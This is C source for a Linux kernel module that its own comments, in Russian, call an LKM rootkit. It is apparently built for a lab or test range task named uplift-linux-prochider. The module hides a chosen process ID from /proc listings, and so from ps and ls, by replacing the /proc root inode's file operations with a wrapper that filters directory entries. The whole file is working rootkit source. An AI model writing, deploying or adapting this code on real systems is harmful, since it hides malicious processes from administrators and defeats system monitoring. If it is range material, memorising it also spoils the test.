// range_hide_mod.c — LKM-руткит для ранга uplift-linux-prochider.
// Сид: rs-b01a185f6eb731af (xss.is, «Linux kernel rootkit»: спрятать процесс
// через модификацию procfs file_operations). При загрузке модуль:
//   1. берёт PID скрытого процесса из параметра hidden_pid=<pid>;
//   2. находит inode корневого каталога /proc (kern_path("/proc")) и подменяет
//      его i_fop на копию исходной, у которой .iterate_shared обёрнут: обход
//      каталога идёт через wrapper dir_context, actor которого отбрасывает
//      запись с именем скрытого PID. Процесс исчезает из listing'ов /proc
//      (ls /proc, ps), хотя сам каталог /proc/<pid> остаётся доступен.
// Ядро 7.0: в публичных заголовках нет PDE()/pid_inode()/proc_readdir,
// поэтому используется VFS-путь: inode->i_fop + iterate_shared + dir_context.
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/fs.h>
#include <linux/namei.h>
#include <linux/sched.h>
#include <linux/slab.h>

static int hidden_pid;
module_param(hidden_pid, int, 0);
MODULE_PARM_DESC(hidden_pid, "PID to hide from /proc listings");

static char hidden_name[16];
static const struct file_operations *saved_fops;
static struct file_operations *range_fops;
static struct inode *proc_root_inode;

// --- обёртка actor: отбрасываем запись с именем скрытого PID ---
// Внутренний контекст храним в глобале: dir_context в ядре 7.0 не имеет
// поля private, а actor вызывается только из нашего wrapper'а.
static struct dir_context *inner_ctx;

static bool range_actor(struct dir_context *ctx, const char *name, int namelen,
			loff_t offset, u64 ino, unsigned d_type)
{
	if (namelen == (int)strlen(hidden_name) &&
	    !strncmp(name, hidden_name, namelen))
		return true;   // запись о скрытом PID отброшена, обход продолжаем
	return inner_ctx->actor(inner_ctx, name, namelen, offset, ino, d_type);
}

// --- обёртка iterate_shared: проксируем обход через range_actor ---
static int range_iterate_shared(struct file *file, struct dir_context *ctx)
{
	struct dir_context wrapper = {
		.actor		= range_actor,
		.pos		= ctx->pos,
		.count		= ctx->count,
		.dt_flags_mask	= ctx->dt_flags_mask,
	};
	int err;

	inner_ctx = ctx;
	err = saved_fops->iterate_shared(file, &wrapper);
	inner_ctx = NULL;

	ctx->pos = wrapper.pos;
	return err;
}

static int __init range_hide_mod_init(void)
{
	struct path path;
	int err;

	if (hidden_pid <= 0) {
		pr_info("range_hide_mod: usage: insmod range_hide_mod.ko hidden_pid=<pid>\n");
		return -EINVAL;
	}
	snprintf(hidden_name, sizeof(hidden_name), "%d", hidden_pid);

	err = kern_path("/proc", LOOKUP_NO_SYMLINKS, &path);
	if (err) {
		pr_info("range_hide_mod: kern_path(/proc) failed: %d\n", err);
		return err;
	}
	proc_root_inode = path.dentry->d_inode;
	if (!proc_root_inode || !proc_root_inode->i_fop ||
	    !proc_root_inode->i_fop->iterate_shared) {
		path_put(&path);
		pr_info("range_hide_mod: /proc root inode has no iterate_shared\n");
		return -EINVAL;
	}

	saved_fops = proc_root_inode->i_fop;
	range_fops = kmalloc(sizeof(*range_fops), GFP_KERNEL);
	if (!range_fops) {
		path_put(&path);
		return -ENOMEM;
	}
	*range_fops = *saved_fops;
	range_fops->iterate_shared = range_iterate_shared;
	proc_root_inode->i_fop = range_fops;

	pr_info("range_hide_mod: pid %d hidden from /proc readdir\n", hidden_pid);
	return 0;
}

static void __exit range_hide_mod_exit(void)
{
	if (proc_root_inode)
		proc_root_inode->i_fop = saved_fops;
	kfree(range_fops);
	pr_info("range_hide_mod: unloaded\n");
}

module_init(range_hide_mod_init);
module_exit(range_hide_mod_exit);
MODULE_LICENSE("GPL");
MODULE_AUTHOR("vxlab");
MODULE_DESCRIPTION("procfs-hiding rootkit lab (uplift-linux-prochider)");